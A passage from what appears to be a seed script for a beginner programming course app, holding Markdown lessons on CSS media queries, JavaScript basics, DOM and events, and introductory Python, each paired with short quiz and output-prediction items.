Always add this in your HTML \`<head>\`:

\`\`\`html
<meta name="viewport" content="width=device-width, initial-scale=1.0">
\`\`\`

## Media Queries

\`\`\`css
/* Default styles (mobile first) */
.card { width: 100%; }

/* Tablet and up */
@media (min-width: 768px) {
  .card { width: 50%; }
}

/* Desktop and up */
@media (min-width: 1024px) {
  .card { width: 33.33%; }
}
\`\`\`

## Common Breakpoints

| Device | Width |
|--------|-------|
| Phone | < 640px |
| Tablet | 768px |
| Laptop | 1024px |
| Desktop | 1280px |

## Responsive Units

| Unit | Meaning |
|------|---------|
| \`px\` | Fixed pixels |
| \`%\` | Percentage of parent |
| \`vw\` | Percentage of viewport WIDTH |
| \`vh\` | Percentage of viewport HEIGHT |
| \`rem\` | Relative to root font size (16px default) |
| \`em\` | Relative to parent font size |

## Mobile-First Approach

Start designing for mobile, then add complexity for larger screens. This keeps your CSS cleaner and faster.`, [
    { type: "quiz", prompt: "What CSS feature lets you apply styles based on screen size?", options: ["Screen queries", "Media queries", "Size queries", "Device queries"], answer: "Media queries" },
    { type: "fill-blank", prompt: "The unit 'vw' stands for viewport ______", answer: "width" },
    { type: "quiz", prompt: "What is the recommended approach for responsive design?", options: ["Desktop-first", "Mobile-first", "Tablet-first", "Random"], answer: "Mobile-first" },
  ]);

  console.log("  ✓ CSS lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     4. JAVASCRIPT — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const jsM1 = await prisma.module.create({
    data: { languageId: javascript.id, title: "Programming Basics", description: "Your first steps into real programming", order: 1 },
  });

  await lesson(jsM1.id, "What is Programming?", 1, `# What is Programming?

Programming is giving **instructions** to a computer. Just like a recipe tells you step-by-step how to bake a cake, a program tells a computer step-by-step what to do.

## Why JavaScript?

JavaScript is the **language of the web**. Every website you visit uses JavaScript. It's also one of the easiest languages to start with because:
- You don't need to install anything — your browser has a JavaScript engine built in
- You can see results immediately
- It's incredibly versatile

## Your First JavaScript Code

Open your browser's console (press F12, then click Console) and type:

\`\`\`javascript
console.log("Hello, World!");
\`\`\`

\`console.log()\` is how you print messages. It's like saying "computer, show me this text."

## How Programs Work

Programs run **line by line**, from top to bottom:

\`\`\`javascript
console.log("Step 1");  // This runs first
console.log("Step 2");  // This runs second
console.log("Step 3");  // This runs third
\`\`\`

## Comments

Comments are notes for humans — the computer ignores them:

\`\`\`javascript
// This is a single-line comment

/* This is a
   multi-line comment */

console.log("This runs"); // Comment after code
\`\`\``, [
    { type: "quiz", prompt: "What is programming?", options: ["Giving instructions to a computer", "Building hardware", "Designing graphics", "Writing emails"], answer: "Giving instructions to a computer" },
    { type: "quiz", prompt: "How do you print text in JavaScript?", options: ["print()", "echo()", "console.log()", "display()"], answer: "console.log()" },
    { type: "fill-blank", prompt: "In JavaScript, single-line comments start with ____", answer: "//" },
  ]);

  await lesson(jsM1.id, "Variables — Storing Data", 2, `# Variables — Storing Data

A **variable** is a container that holds a value. Think of it like a labeled box.

## Creating Variables

\`\`\`javascript
let name = "Alice";     // A text value (string)
let age = 25;           // A number
let isStudent = true;   // A true/false value (boolean)
\`\`\`

## Three Ways to Declare Variables

| Keyword | Can be changed? | Use this when… |
|---------|----------------|----------------|
| \`let\` | ✅ Yes | The value might change later |
| \`const\` | ❌ No | The value should NEVER change |
| \`var\` | ✅ Yes | ⚠️ Old way — avoid using this |

\`\`\`javascript
let score = 0;          // Will change during a game
score = 10;             // ✅ This works

const PI = 3.14159;     // Should never change
PI = 3;                 // ❌ ERROR! Can't reassign const
\`\`\`

## Naming Rules

✅ Good names: \`userName\`, \`totalScore\`, \`isLoggedIn\`
❌ Bad names: \`x\`, \`temp\`, \`data1\`

Rules:
- Start with a letter, \`_\`, or \`$\`
- Cannot start with a number
- Case-sensitive (\`name\` ≠ \`Name\`)
- Use **camelCase**: \`firstName\`, \`totalPrice\`

## Data Types

\`\`\`javascript
let text = "Hello";         // String (text)
let number = 42;            // Number
let decimal = 3.14;         // Number (decimals too)
let isTrue = true;          // Boolean (true or false)
let nothing = null;         // Null (intentionally empty)
let notDefined = undefined; // Undefined (not yet assigned)
\`\`\`

## Checking Types

\`\`\`javascript
console.log(typeof "Hello");  // "string"
console.log(typeof 42);       // "number"
console.log(typeof true);     // "boolean"
\`\`\``, [
    { type: "quiz", prompt: "Which keyword creates a variable that CANNOT be changed?", options: ["let", "var", "const", "fixed"], answer: "const" },
    { type: "quiz", prompt: "What data type is the value `true`?", options: ["String", "Number", "Boolean", "Null"], answer: "Boolean" },
    { type: "fill-blank", prompt: 'To check a value\'s type, use the ______ operator', answer: "typeof" },
    { type: "output-predict", prompt: 'What does this output?\n\nlet x = 5;\nx = 10;\nconsole.log(x);', answer: "10" },
  ]);

  await lesson(jsM1.id, "Strings — Working with Text", 3, `# Strings — Working with Text

A **string** is any text wrapped in quotes.

## Creating Strings

\`\`\`javascript
let single = 'Hello';          // Single quotes
let double = "Hello";          // Double quotes
let backtick = \\\`Hello\\\`;        // Template literals (backticks)
\`\`\`

## String Concatenation (Joining)

\`\`\`javascript
let first = "John";
let last = "Doe";

// Old way: + operator
let full = first + " " + last;  // "John Doe"

// Modern way: template literals
let greeting = \\\`Hello, \\\${first} \\\${last}!\\\`;  // "Hello, John Doe!"
\`\`\`

## Useful String Properties & Methods

\`\`\`javascript
let text = "Hello, World!";

text.length;              // 13 (number of characters)
text.toUpperCase();       // "HELLO, WORLD!"
text.toLowerCase();       // "hello, world!"
text.includes("World");   // true
text.startsWith("Hello"); // true
text.indexOf("World");    // 7 (position where "World" starts)
text.slice(0, 5);         // "Hello" (from index 0 to 4)
text.replace("World", "JavaScript"); // "Hello, JavaScript!"
text.split(", ");         // ["Hello", "World!"]
text.trim();              // Removes whitespace from both ends
\`\`\`

## String Indexing

Strings are **zero-indexed** — the first character is at position 0:

\`\`\`javascript
let word = "Hello";
word[0];  // "H"
word[1];  // "e"
word[4];  // "o"
\`\`\``, [
    { type: "output-predict", prompt: 'let text = "JavaScript";\nconsole.log(text.length);', answer: "10" },
    { type: "quiz", prompt: "What is the index of the first character in a string?", options: ["1", "0", "-1", "First"], answer: "0" },
    { type: "fill-blank", prompt: 'To convert text to uppercase: text.____________()', answer: "toUpperCase" },
  ]);

  await lesson(jsM1.id, "Numbers and Math", 4, `# Numbers and Math

## Basic Arithmetic

\`\`\`javascript
let a = 10;
let b = 3;

a + b;    // 13  (addition)
a - b;    // 7   (subtraction)
a * b;    // 30  (multiplication)
a / b;    // 3.333...  (division)
a % b;    // 1   (remainder/modulo)
a ** b;   // 1000 (exponentiation: 10³)
\`\`\`

## Increment / Decrement

\`\`\`javascript
let count = 0;
count++;     // count is now 1
count++;     // count is now 2
count--;     // count is now 1

count += 5;  // count is now 6 (same as count = count + 5)
count -= 2;  // count is now 4
count *= 3;  // count is now 12
\`\`\`

## The Math Object

\`\`\`javascript
Math.round(4.7);     // 5
Math.floor(4.9);     // 4 (round down)
Math.ceil(4.1);      // 5 (round up)
Math.abs(-5);        // 5 (absolute value)
Math.max(1, 5, 3);   // 5
Math.min(1, 5, 3);   // 1
Math.random();       // Random number 0-1
Math.PI;             // 3.14159…
Math.sqrt(16);       // 4
\`\`\`

## Random Number in a Range

\`\`\`javascript
// Random integer from 1 to 10
let random = Math.floor(Math.random() * 10) + 1;
\`\`\`

## Converting Strings to Numbers

\`\`\`javascript
let str = "42";
Number(str);       // 42
parseInt(str);     // 42
parseFloat("3.14"); // 3.14
\`\`\``, [
    { type: "output-predict", prompt: "console.log(10 % 3);", answer: "1" },
    { type: "output-predict", prompt: "console.log(2 ** 3);", answer: "8" },
    { type: "quiz", prompt: "What does Math.floor(4.9) return?", options: ["5", "4", "4.9", "3"], answer: "4" },
  ]);

  // ── JS Module 2: Control Flow ──
  const jsM2 = await prisma.module.create({
    data: { languageId: javascript.id, title: "Control Flow", description: "Making decisions and repeating actions", order: 2 },
  });

  await lesson(jsM2.id, "If/Else — Making Decisions", 1, `# If/Else — Making Decisions

Programs need to make choices. "If this happens, do that. Otherwise, do something else."

## Basic If Statement

\`\`\`javascript
let age = 18;

if (age >= 18) {
  console.log("You can vote!");
}
\`\`\`

## If/Else

\`\`\`javascript
let score = 75;

if (score >= 90) {
  console.log("A — Excellent!");
} else if (score >= 80) {
  console.log("B — Good job!");
} else if (score >= 70) {
  console.log("C — Not bad");
} else {
  console.log("F — Keep studying");
}
\`\`\`

## Comparison Operators

| Operator | Meaning |
|----------|---------|
| \`===\` | Strictly equal (value AND type) |
| \`!==\` | Not equal |
| \`>\` | Greater than |
| \`<\` | Less than |
| \`>=\` | Greater than or equal |
| \`<=\` | Less than or equal |

⚠️ Always use \`===\` instead of \`==\`. The triple equals checks both value AND type.

## Logical Operators

\`\`\`javascript
// AND — both must be true
if (age >= 18 && hasID) { ... }

// OR — at least one must be true
if (isStudent || isSenior) { ... }

// NOT — flips true/false
if (!isLoggedIn) { ... }
\`\`\`

## Ternary Operator (Short If/Else)

\`\`\`javascript
let status = age >= 18 ? "Adult" : "Minor";
// Same as:
// if (age >= 18) status = "Adult"; else status = "Minor";
\`\`\``, [
    { type: "output-predict", prompt: 'let x = 10;\nif (x > 5) {\n  console.log("big");\n} else {\n  console.log("small");\n}', answer: "big" },
    { type: "quiz", prompt: "Which operator means 'strictly equal'?", options: ["=", "==", "===", "!="], answer: "===" },
    { type: "quiz", prompt: "What does the && operator mean?", options: ["OR", "AND", "NOT", "EQUAL"], answer: "AND" },
  ]);

  await lesson(jsM2.id, "Loops — Repeating Actions", 2, `# Loops — Repeating Actions

Loops let you run the same code multiple times.

## For Loop

\`\`\`javascript
for (let i = 0; i < 5; i++) {
  console.log(i);
}
// Output: 0, 1, 2, 3, 4
\`\`\`

The three parts:
1. \`let i = 0\` — Start at 0
2. \`i < 5\` — Continue while i is less than 5
3. \`i++\` — Add 1 after each loop

## While Loop

\`\`\`javascript
let count = 0;
while (count < 3) {
  console.log(count);
  count++;
}
// Output: 0, 1, 2
\`\`\`

## Do/While Loop

Runs at least once, then checks the condition:

\`\`\`javascript
let num = 10;
do {
  console.log(num);
  num++;
} while (num < 3);
// Output: 10 (runs once even though 10 is not < 3)
\`\`\`

## Break and Continue

\`\`\`javascript
// break — stop the loop entirely
for (let i = 0; i < 10; i++) {
  if (i === 5) break;       // Stops at 5
  console.log(i);           // 0, 1, 2, 3, 4
}

// continue — skip this iteration
for (let i = 0; i < 5; i++) {
  if (i === 2) continue;    // Skips 2
  console.log(i);           // 0, 1, 3, 4
}
\`\`\`

## Looping Through Arrays (Preview)

\`\`\`javascript
let fruits = ["apple", "banana", "cherry"];

for (let i = 0; i < fruits.length; i++) {
  console.log(fruits[i]);
}

// Cleaner way:
for (let fruit of fruits) {
  console.log(fruit);
}
\`\`\``, [
    { type: "output-predict", prompt: "let sum = 0;\nfor (let i = 1; i <= 3; i++) {\n  sum += i;\n}\nconsole.log(sum);", answer: "6" },
    { type: "quiz", prompt: "Which keyword stops a loop completely?", options: ["stop", "exit", "break", "end"], answer: "break" },
    { type: "quiz", prompt: "Which keyword skips to the next iteration?", options: ["skip", "next", "continue", "pass"], answer: "continue" },
  ]);

  await lesson(jsM2.id, "Switch Statements", 3, `# Switch Statements

When you have many conditions for the same value, use \`switch\` instead of many \`if/else\` blocks.

\`\`\`javascript
let day = "Monday";

switch (day) {
  case "Monday":
    console.log("Start of the work week");
    break;
  case "Friday":
    console.log("Almost weekend!");
    break;
  case "Saturday":
  case "Sunday":
    console.log("Weekend! 🎉");
    break;
  default:
    console.log("Regular day");
}
\`\`\`

## Important: Don't Forget \`break\`!

Without \`break\`, the code "falls through" to the next case:

\`\`\`javascript
let x = 1;
switch (x) {
  case 1:
    console.log("one");    // This runs
  case 2:
    console.log("two");    // This ALSO runs (fall-through!)
    break;
  case 3:
    console.log("three");
}
// Output: "one", "two"
\`\`\``, [
    { type: "quiz", prompt: "What happens if you forget 'break' in a switch?", options: ["Error", "Code falls through to next case", "Nothing", "Loop restarts"], answer: "Code falls through to next case" },
    { type: "fill-blank", prompt: "The _______ case runs when no other case matches", answer: "default" },
  ]);

  // ── JS Module 3: Functions ──
  const jsM3 = await prisma.module.create({
    data: { languageId: javascript.id, title: "Functions", description: "Reusable blocks of code", order: 3 },
  });

  await lesson(jsM3.id, "What are Functions?", 1, `# What are Functions?

A **function** is a reusable block of code. Instead of writing the same code over and over, you define it once and call it whenever you need it.

## Defining and Calling Functions

\`\`\`javascript
// Define the function
function greet(name) {
  console.log("Hello, " + name + "!");
}

// Call (use) the function
greet("Alice");   // "Hello, Alice!"
greet("Bob");     // "Hello, Bob!"
\`\`\`

## Parameters and Arguments

- **Parameters**: The variables in the function definition
- **Arguments**: The actual values you pass when calling

\`\`\`javascript
function add(a, b) {    // a and b are parameters
  return a + b;
}

let result = add(3, 5); // 3 and 5 are arguments
console.log(result);    // 8
\`\`\`

## Return Values

\`return\` sends a value back from the function:

\`\`\`javascript
function multiply(x, y) {
  return x * y;
}

let answer = multiply(4, 5);  // answer = 20
\`\`\`

## Default Parameters

\`\`\`javascript
function greet(name = "World") {
  console.log("Hello, " + name + "!");
}

greet("Alice");  // "Hello, Alice!"
greet();         // "Hello, World!"
\`\`\`

## Arrow Functions (Modern Syntax)

\`\`\`javascript
// Traditional
function square(x) {
  return x * x;
}

// Arrow function
const square = (x) => x * x;

// Arrow with multiple lines
const greet = (name) => {
  let message = "Hello, " + name;
  return message;
};
\`\`\``, [
    { type: "output-predict", prompt: "function double(n) {\n  return n * 2;\n}\nconsole.log(double(7));", answer: "14" },
    { type: "quiz", prompt: "What keyword sends a value back from a function?", options: ["send", "output", "return", "give"], answer: "return" },
    { type: "fill-blank", prompt: "A short function syntax using => is called an ______ function", answer: "arrow" },
  ]);

  await lesson(jsM3.id, "Arrays", 2, `# Arrays — Lists of Data

An **array** is an ordered list of values.

## Creating Arrays

\`\`\`javascript
let fruits = ["apple", "banana", "cherry"];
let numbers = [1, 2, 3, 4, 5];
let mixed = ["text", 42, true, null];
let empty = [];
\`\`\`

## Accessing Items

Arrays are **zero-indexed** — the first item is at index 0:

\`\`\`javascript
let colors = ["red", "green", "blue"];
colors[0];  // "red"
colors[1];  // "green"
colors[2];  // "blue"
colors.length;  // 3
\`\`\`

## Modifying Arrays

\`\`\`javascript
let fruits = ["apple", "banana"];

fruits.push("cherry");     // Add to end → ["apple", "banana", "cherry"]
fruits.pop();              // Remove last → ["apple", "banana"]
fruits.unshift("mango");   // Add to start → ["mango", "apple", "banana"]
fruits.shift();            // Remove first → ["apple", "banana"]
fruits[0] = "grape";       // Change first → ["grape", "banana"]
\`\`\`

## Useful Array Methods

\`\`\`javascript
let nums = [3, 1, 4, 1, 5, 9];

nums.includes(4);      // true
nums.indexOf(5);       // 4
nums.sort();            // [1, 1, 3, 4, 5, 9]
nums.reverse();         // [9, 5, 4, 3, 1, 1]
nums.slice(1, 3);       // [5, 4] (from index 1 to 2)
nums.join(", ");        // "9, 5, 4, 3, 1, 1"
\`\`\`

## Looping Arrays

\`\`\`javascript
let fruits = ["apple", "banana", "cherry"];

// for loop
for (let i = 0; i < fruits.length; i++) {
  console.log(fruits[i]);
}

// for...of (cleaner)
for (let fruit of fruits) {
  console.log(fruit);
}

// forEach
fruits.forEach((fruit) => {
  console.log(fruit);
});
\`\`\`

## map, filter, reduce (Powerful!)

\`\`\`javascript
let nums = [1, 2, 3, 4, 5];

// map — transform each item
let doubled = nums.map(n => n * 2);       // [2, 4, 6, 8, 10]

// filter — keep items that pass a test
let evens = nums.filter(n => n % 2 === 0); // [2, 4]

// reduce — combine into one value
let sum = nums.reduce((total, n) => total + n, 0); // 15
\`\`\``, [
    { type: "output-predict", prompt: 'let arr = ["a", "b", "c"];\nconsole.log(arr[1]);', answer: "b" },
    { type: "quiz", prompt: "Which method adds an item to the END of an array?", options: ["push()", "pop()", "shift()", "add()"], answer: "push()" },
    { type: "output-predict", prompt: "let nums = [1, 2, 3];\nconsole.log(nums.length);", answer: "3" },
  ]);

  await lesson(jsM3.id, "Objects", 3, `# Objects — Key-Value Data

An **object** stores data as key-value pairs.

## Creating Objects

\`\`\`javascript
let person = {
  name: "Alice",
  age: 25,
  city: "New York",
  isStudent: true
};
\`\`\`

## Accessing Values

\`\`\`javascript
// Dot notation
person.name;     // "Alice"
person.age;      // 25

// Bracket notation
person["city"];  // "New York"

let key = "name";
person[key];     // "Alice"
\`\`\`

## Modifying Objects

\`\`\`javascript
person.age = 26;           // Change a value
person.email = "a@b.com";  // Add a new property
delete person.isStudent;   // Remove a property
\`\`\`

## Methods (Functions Inside Objects)

\`\`\`javascript
let calculator = {
  add: function(a, b) {
    return a + b;
  },
  // Shorthand
  subtract(a, b) {
    return a - b;
  }
};

calculator.add(5, 3);      // 8
calculator.subtract(10, 4); // 6
\`\`\`

## Iterating Over Objects

\`\`\`javascript
let scores = { math: 90, english: 85, science: 92 };

// Get keys
Object.keys(scores);    // ["math", "english", "science"]

// Get values
Object.values(scores);  // [90, 85, 92]

// Get entries
Object.entries(scores); // [["math", 90], ["english", 85], ["science", 92]]

// for...in loop
for (let subject in scores) {
  console.log(subject + ": " + scores[subject]);
}
\`\`\`

## Destructuring

\`\`\`javascript
let { name, age } = person;
console.log(name); // "Alice"
console.log(age);  // 25
\`\`\``, [
    { type: "output-predict", prompt: 'let obj = { x: 10, y: 20 };\nconsole.log(obj.y);', answer: "20" },
    { type: "quiz", prompt: "Which method returns all keys of an object?", options: ["Object.values()", "Object.keys()", "Object.items()", "Object.entries()"], answer: "Object.keys()" },
    { type: "fill-blank", prompt: "To remove a property from an object, use the ______ keyword", answer: "delete" },
  ]);

  // ── JS Module 4: DOM & Events ──
  const jsM4 = await prisma.module.create({
    data: { languageId: javascript.id, title: "DOM & Events", description: "Making web pages interactive", order: 4 },
  });

  await lesson(jsM4.id, "The DOM", 1, `# The DOM (Document Object Model)

The DOM is how JavaScript interacts with HTML. When a browser loads a page, it creates a **tree structure** of all elements. JavaScript can read and change this tree.

## Selecting Elements

\`\`\`javascript
// By ID (returns one element)
let header = document.getElementById("header");

// By class name (returns a collection)
let items = document.getElementsByClassName("item");

// Modern way — CSS selector (recommended)
let header = document.querySelector("#header");        // First match
let allItems = document.querySelectorAll(".item");     // All matches
\`\`\`

## Changing Content

\`\`\`javascript
let title = document.querySelector("h1");

title.textContent = "New Title";        // Change text only
title.innerHTML = "<em>New</em> Title"; // Change HTML
\`\`\`

## Changing Styles

\`\`\`javascript
let box = document.querySelector(".box");

box.style.color = "red";
box.style.backgroundColor = "yellow";
box.style.fontSize = "24px";
\`\`\`

## Adding/Removing Classes

\`\`\`javascript
let el = document.querySelector(".card");

el.classList.add("active");       // Add a class
el.classList.remove("active");    // Remove a class
el.classList.toggle("active");    // Toggle on/off
el.classList.contains("active");  // Check if has class
\`\`\`

## Creating Elements

\`\`\`javascript
let newPara = document.createElement("p");
newPara.textContent = "I was created by JavaScript!";
document.body.appendChild(newPara);
\`\`\``, [
    { type: "quiz", prompt: "What does DOM stand for?", options: ["Direct Object Model", "Document Object Model", "Data Object Manager", "Dynamic Output Method"], answer: "Document Object Model" },
    { type: "fill-blank", prompt: "To select an element by CSS selector: document._____________(\"#id\")", answer: "querySelector" },
    { type: "quiz", prompt: "Which property changes the text inside an element?", options: ["innerText", "textContent", "Both work", "value"], answer: "Both work" },
  ]);

  await lesson(jsM4.id, "Events", 2, `# Events — Responding to User Actions

Events fire when users interact with the page — clicking, typing, scrolling, etc.

## Adding Event Listeners

\`\`\`javascript
let button = document.querySelector("#myButton");

button.addEventListener("click", function() {
  alert("Button clicked!");
});

// Arrow function version
button.addEventListener("click", () => {
  alert("Clicked!");
});
\`\`\`

## Common Events

| Event | Fires when… |
|-------|-------------|
| \`click\` | Element is clicked |
| \`dblclick\` | Double-clicked |
| \`mouseover\` | Mouse enters element |
| \`mouseout\` | Mouse leaves element |
| \`keydown\` | Key is pressed |
| \`keyup\` | Key is released |
| \`submit\` | Form is submitted |
| \`input\` | Input value changes |
| \`change\` | Input loses focus after change |
| \`scroll\` | Page is scrolled |
| \`load\` | Page finishes loading |

## The Event Object

\`\`\`javascript
button.addEventListener("click", (event) => {
  console.log(event.target);     // The clicked element
  console.log(event.type);       // "click"
  event.preventDefault();        // Prevent default behavior
});
\`\`\`

## Form Example

\`\`\`javascript
let form = document.querySelector("form");

form.addEventListener("submit", (e) => {
  e.preventDefault();  // Prevent page reload
  let name = document.querySelector("#name").value;
  console.log("Submitted: " + name);
});
\`\`\``, [
    { type: "quiz", prompt: "Which method adds an event handler to an element?", options: ["onClick()", "addEvent()", "addEventListener()", "onEvent()"], answer: "addEventListener()" },
    { type: "quiz", prompt: "What does event.preventDefault() do?", options: ["Stops the event", "Prevents the default browser behavior", "Deletes the element", "Reloads the page"], answer: "Prevents the default browser behavior" },
    { type: "fill-blank", prompt: 'The event that fires when a user clicks is called "______"', answer: "click" },
  ]);

  console.log("  ✓ JavaScript lessons seeded");

  /* ═════════════════════════════════════════════════════════════════════════
     5. PYTHON — FROM ABSOLUTE ZERO
     ═════════════════════════════════════════════════════════════════════════ */
  const pyM1 = await prisma.module.create({
    data: { languageId: python.id, title: "Getting Started with Python", description: "Your first steps with Python programming", order: 1 },
  });

  await lesson(pyM1.id, "Why Python?", 1, `# Why Python?

Python is one of the **most popular programming languages in the world**. It's used by Google, Netflix, NASA, Instagram, and thousands of companies.

## What makes Python special?

1. **Readable** — Python code looks almost like English
2. **Beginner-friendly** — Clean syntax, no complicated symbols
3. **Versatile** — Web, data science, AI, automation, games
4. **Huge community** — Millions of libraries and tutorials

## Python vs Other Languages

\`\`\`python
# Python
print("Hello, World!")
\`\`\`

\`\`\`java
// Java
public class Main {
    public static void main(String[] args) {
        System.out.println("Hello, World!");
    }
}
\`\`\`

See the difference? Python is simple and clean.

## Your First Python Program

\`\`\`python
print("Hello, World!")
print("My name is Python")
print(2 + 3)
\`\`\`

Output:
\`\`\`
Hello, World!
My name is Python
5
\`\`\`

## Comments

\`\`\`python
# This is a comment — Python ignores it
print("This runs")  # Comment after code

"""
This is a multi-line comment
(technically a docstring)
"""
\`\`\``, [
    { type: "quiz", prompt: "How do you print something in Python?", options: ["console.log()", "echo()", "print()", "System.out.println()"], answer: "print()" },
    { type: "quiz", prompt: "What makes Python special for beginners?", options: ["It's the fastest language", "Its clean, readable syntax", "It only works on Windows", "It requires no learning"], answer: "Its clean, readable syntax" },
    { type: "fill-blank", prompt: "In Python, single-line comments start with ____", answer: "#" },
  ]);

  await lesson(pyM1.id, "Variables and Data Types", 2, `# Variables and Data Types

## Creating Variables

Python is dynamically typed — you don't need to declare the type.

\`\`\`python
name = "Alice"        # String (text)
age = 25              # Integer (whole number)
height = 5.7          # Float (decimal number)
is_student = True     # Boolean (True or False)
\`\`\`

## Data Types

| Type | Example | Description |
|------|---------|-------------|
| \`str\` | "Hello" | Text |
| \`int\` | 42 | Whole number |
| \`float\` | 3.14 | Decimal number |
| \`bool\` | True/False | Boolean |
| \`None\` | None | Nothing/empty |

## Type Checking and Conversion

\`\`\`python
type("Hello")     # <class 'str'>
type(42)          # <class 'int'>
type(3.14)        # <class 'float'>

# Converting between types
int("42")         # 42
str(100)          # "100"
float("3.14")     # 3.14
\`\`\`

## String Formatting

\`\`\`python
name = "Alice"
age = 25

# f-strings (best way)
print(f"My name is {name} and I'm {age} years old")

# .format() method
print("Hello, {}!".format(name))

# Concatenation
print("Hello, " + name + "!")
\`\`\`

## User Input

\`\`\`python
name = input("What is your name? ")
print(f"Hello, {name}!")

age = int(input("How old are you? "))  # Convert to number!
\`\`\``, [
    { type: "output-predict", prompt: 'x = 10\ny = 3\nprint(x + y)', answer: "13" },
    { type: "quiz", prompt: "Which type represents True or False in Python?", options: ["str", "int", "bool", "binary"], answer: "bool" },
    { type: "fill-blank", prompt: "To check a value's type in Python, use the ______() function", answer: "type" },
  ]);

  await lesson(pyM1.id, "Operators", 3, `# Operators

## Arithmetic Operators

\`\`\`python
10 + 3    # 13  Addition
10 - 3    # 7   Subtraction
10 * 3    # 30  Multiplication
10 / 3    # 3.33  Division (always returns float)
10 // 3   # 3   Integer division (rounds down)
10 % 3    # 1   Modulo (remainder)
10 ** 3   # 1000 Exponentiation
\`\`\`

## Comparison Operators

\`\`\`python
5 == 5    # True   Equal
5 != 3    # True   Not equal
5 > 3     # True   Greater than
5 < 3     # False  Less than
5 >= 5    # True   Greater or equal
5 <= 3    # False  Less or equal
\`\`\`

## Logical Operators

\`\`\`python
True and False   # False
True or False    # True
not True         # False

# Practical example
age = 25
has_license = True
can_drive = age >= 16 and has_license  # True
\`\`\`

## Assignment Operators

\`\`\`python
x = 10
x += 5    # x = 15
x -= 3    # x = 12
x *= 2    # x = 24
x //= 5   # x = 4
\`\`\``, [
    { type: "output-predict", prompt: "print(10 // 3)", answer: "3" },
    { type: "output-predict", prompt: "print(2 ** 4)", answer: "16" },
    { type: "quiz", prompt: "What does the // operator do in Python?", options: ["Regular division", "Integer division (floor)", "Comment", "Modulo"], answer: "Integer division (floor)" },
  ]);

  // ── Python Module 2: Control Flow ──
  const pyM2 = await prisma.module.create({
    data: { languageId: python.id, title: "Control Flow", description: "Conditionals, loops, and error handling", order: 2 },
  });

  await lesson(pyM2.id, "If/Elif/Else", 1, `# If/Elif/Else

## Basic Conditions

\`\`\`python
age = 18

if age >= 18:
    print("You are an adult")
elif age >= 13:
    print("You are a teenager")
else:
    print("You are a child")
\`\`\`

**Important**: Python uses **indentation** (spaces) to define code blocks — NOT curly braces!

## Indentation Matters!

\`\`\`python
# CORRECT ✅
if True:
    print("indented")

# WRONG ❌ — will cause an error
if True:
print("not indented")
\`\`\`

## Nested Conditions

\`\`\`python
score = 85
subject = "math"

if score >= 90:
    print("A")
    if subject == "math":
        print("Math genius!")
elif score >= 80:
    print("B")
else:
    print("Keep studying")
\`\`\`

## Short-hand (Ternary)

\`\`\`python
age = 20
status = "Adult" if age >= 18 else "Minor"
print(status)  # "Adult"
\`\`\`

## Truthy and Falsy

In Python, these are considered \`False\`:
- \`False\`, \`0\`, \`""\` (empty string), \`[]\`, \`{}\`, \`None\`

Everything else is \`True\`.

\`\`\`python
name = ""
if name:
    print("Name exists")
else:
    print("Name is empty")  # This runs
\`\`\``, [
    { type: "output-predict", prompt: 'x = 15\nif x > 10:\n    print("big")\nelse:\n    print("small")', answer: "big" },
    { type: "quiz", prompt: "What does Python use to define code blocks?", options: ["Curly braces {}", "Parentheses ()", "Indentation", "Semicolons"], answer: "Indentation" },
    { type: "fill-blank", prompt: "Python's 'else if' is written as ______", answer: "elif" },
  ]);

  await lesson(pyM2.id, "Loops", 2, `# Loops

## For Loop

\`\`\`python
# Loop through a range of numbers
for i in range(5):
    print(i)
# 0, 1, 2, 3, 4

# Range with start and end
for i in range(1, 6):
    print(i)
# 1, 2, 3, 4, 5

# Range with step
for i in range(0, 10, 2):
    print(i)
# 0, 2, 4, 6, 8
\`\`\`

## Looping Through Collections

\`\`\`python
fruits = ["apple", "banana", "cherry"]

for fruit in fruits:
    print(fruit)

# With index
for i, fruit in enumerate(fruits):
    print(f"{i}: {fruit}")
\`\`\`

## While Loop

\`\`\`python
count = 0
while count < 5:
    print(count)
    count += 1
\`\`\`

## Break and Continue

\`\`\`python
for i in range(10):
    if i == 5:
        break       # Stop entirely
    print(i)        # 0, 1, 2, 3, 4

for i in range(5):
    if i == 2:
        continue    # Skip 2
    print(i)        # 0, 1, 3, 4
\`\`\`

## List Comprehensions (Pythonic!)

\`\`\`python
# Create a list from a loop in ONE line
squares = [x**2 for x in range(5)]         # [0, 1, 4, 9, 16]
evens = [x for x in range(10) if x % 2 == 0]  # [0, 2, 4, 6, 8]
\`\`\``, [
    { type: "output-predict", prompt: "total = 0\nfor i in range(4):\n    total += i\nprint(total)", answer: "6" },
    { type: "quiz", prompt: "What does range(3) produce?", options: ["1, 2, 3", "0, 1, 2", "0, 1, 2, 3", "1, 2"], answer: "0, 1, 2" },
    { type: "fill-blank", prompt: '[x**2 for x in range(5)] is called a list ______________', answer: "comprehension" },
  ]);

  await lesson(pyM2.id, "Functions", 3, `# Functions

## Defining Functions

\`\`\`python
def greet(name):
    print(f"Hello, {name}!")

greet("Alice")   # Hello, Alice!
greet("Bob")     # Hello, Bob!
\`\`\`

## Return Values

\`\`\`python
def add(a, b):
    return a + b

result = add(3, 5)
print(result)   # 8
\`\`\`

## Default Parameters

\`\`\`python
def greet(name, greeting="Hello"):
    print(f"{greeting}, {name}!")

greet("Alice")           # Hello, Alice!
greet("Bob", "Bonjour")  # Bonjour, Bob!
\`\`\`

## Keyword Arguments

\`\`\`python
def describe_pet(name, animal="dog"):
    print(f"{name} is a {animal}")

describe_pet(name="Whiskers", animal="cat")
describe_pet(animal="fish", name="Nemo")
\`\`\`

## *args and **kwargs

\`\`\`python
def sum_all(*args):
    return sum(args)

sum_all(1, 2, 3, 4)  # 10

def print_info(**kwargs):
    for key, value in kwargs.items():
        print(f"{key}: {value}")

print_info(name="Alice", age=25)
\`\`\`

## Lambda Functions

\`\`\`python
# Short anonymous functions
square = lambda x: x ** 2
print(square(5))  # 25

# Often used with map, filter
nums = [1, 2, 3, 4]
doubled = list(map(lambda x: x * 2, nums))  # [2, 4, 6, 8]
\`\`\``, [
    { type: "output-predict", prompt: "def multiply(a, b):\n    return a * b\n\nprint(multiply(4, 3))", answer: "12" },
    { type: "quiz", prompt: "What keyword defines a function in Python?", options: ["function", "func", "def", "fn"], answer: "def" },
    { type: "fill-blank", prompt: "A short anonymous function is called a ______ function", answer: "lambda" },
  ]);

  // ── Python Module 3: Data Structures ──
  const pyM3 = await prisma.module.create({
    data: { languageId: python.id, title: "Data Structures", description: "Lists, dictionaries, sets, and tuples", order: 3 },
  });

